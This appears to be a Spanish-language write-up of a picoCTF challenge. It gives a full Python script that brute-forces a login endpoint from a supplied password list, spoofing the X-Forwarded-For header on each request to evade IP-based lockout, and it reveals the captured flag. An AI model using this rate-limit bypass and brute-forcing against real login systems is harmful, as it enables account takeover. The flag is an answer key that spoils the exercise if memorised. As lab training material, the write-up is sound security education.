

Bueno nos dicen que tenemos que entrar por fuerza bruta, nos dan las siguientes passwords para probar

```
H3ZdQe9D
4s8RNXkB
G9YKC9r1
J49Q5uuo
ZARenM3b
X68f2Ftm
7IAgfz9e
nL7PeR6k
qz78oOR2
3bVphvph
KbZ5onCD
EfM5yTy8
h9KlW1Gj
oB0UKZ5X
rDRrlgst
xo5MjIYU
K6vkD1ev
yatrLaBx
TcBmTccF
yxMq7WAz
```

Primero probamos como funciona la pagina, si le erramos veremos que nos tira error. Si le erramos por segunda vez veremos que nos bloquea por 20 min para volver a intentarlo.

Podemos probar varias cosas en burpsuite probando borrar algunos headers o poniendo nuevos pero no logramos nada. Buscando en internet encontramos el header  X-Forwarded-For que dice la ip desde la cual se origina la request. El tema es que no se valida del lado de la web por ende podemos modificarla y bypassear el bloqueo por ip.

Podemos usar el intruder de burpsuite para probar cada password variando el valor del header pero con la version comunity es muy muy lento. Nos armamos un script en python usando chatgpt (aunque lo podemos armar nosotros, es bastante sencillo pero chat gpt lo hace bastante bien)

```
#!/usr/bin/env python3
"""
cracker_xff.py
Lee passwords desde un archivo (uno por línea) y hace POST al endpoint de login.
Por cada intento incrementa en 1 el valor de X-Forwarded-For.

Uso:
    python3 cracker_xff.py passwords.txt

Opciones dentro del script:
 - URL: cambiar por la target URL completa (incluye puerto si corresponde)
 - EMAIL: cambiar por el email usado en el request
 - START_XFF: valor inicial (número). Se irá incrementando (1,2,3,...).
 - SLEEP_BETWEEN: segundos a esperar entre requests (float). 0 = sin delay.
"""

import sys
import time
import json
import requests

# --------- CONFIG ----------
URL = "http://amiable-citadel.picoctf.net:61880/login"  # endpoint (usa http/https según corresponda)
EMAIL = "ctf-player@picoctf.org"
START_XFF = 1             # valor inicial de X-Forwarded-For (se incrementa en 1 cada intento)
SLEEP_BETWEEN = 0.05      # segundos entre intentos; ajustalo si hace falta
TIMEOUT = 8               # timeout por request en segundos
HEADERS_BASE = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Accept": "*/*",
    "Content-Type": "application/json",
    "Origin": "*",
    "Referer": "http://amiable-citadel.picoctf.net:51800/",
    "Connection": "keep-alive",
}
# ---------------------------

def try_passwords(passwords_file):
    session = requests.Session()
    start = START_XFF
    attempt = 0

    with open(passwords_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            pw = line.strip()
            if not pw:
                continue
            attempt += 1
            xff_value = str(start + attempt - 1)   # 1,2,3,...
            headers = dict(HEADERS_BASE)
            headers["X-Forwarded-For"] = xff_value

            payload = {"email": EMAIL, "password": pw}
            try:
                resp = session.post(URL, headers=headers, json=payload, timeout=TIMEOUT)
            except requests.RequestException as e:
                print(f"[{attempt}] ERROR request (pw='{pw[:30]}...'): {e}")
                time.sleep(SLEEP_BETWEEN)
                continue

            content_type = resp.headers.get("Content-Type", "")
            text = resp.text.strip()
            print(f"[{attempt}] XFF={xff_value} PW='{pw}' -> HTTP {resp.status_code}")

            # Intentamos parsear JSON si corresponde
            is_success = False
            try:
                j = resp.json()
                # Comprobamos distintas variantes: "success": true, {"success": true}, o un mensaje en otro campo
                if isinstance(j, dict) and j.get("success") is True:
                    is_success = True
                # Si la página devuelve algo distinto, podés adaptar la comprobación aquí
            except ValueError:
                # no JSON
                pass

            # También chequeo por string en body por si devuelve "success":true como texto
            if not is_success:
                if '"success":true' in text.replace(" ", "").lower():
                    is_success = True

            if is_success:
                print(">>> ÉXITO! Password válida encontrada:", pw)
                # Guardar resultado
                with open("found_password.txt", "w", encoding="utf-8") as out:
                    out.write(f"{pw}\nX-Forwarded-For: {xff_value}\nresponse_status: {resp.status_code}\n")
                return pw

            # Si querés ver el cuerpo completo para debug:
            # print("Response body:", text)

            time.sleep(SLEEP_BETWEEN)

    print("Se acabaron las passwords y no se encontró éxito.")
    return None

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Uso: python3 cracker_xff.py <archivo_passwords>")
        sys.exit(1)
    pwfile = sys.argv[1]
    found = try_passwords(pwfile)
    if found:
        print("Terminado: contraseña encontrada:", found)
    else:
        print("Terminado: no se encontró contraseña válida.")
```

Ahi esta explicado pero lo que hace es que va probando las passwords dentro de un txt mientras varia el valor de X-Forwarded-For en cada request.


Con esto conseguimos la flag: 
```
picoCTF{xff_byp4ss_brut3_3477bf15}
```
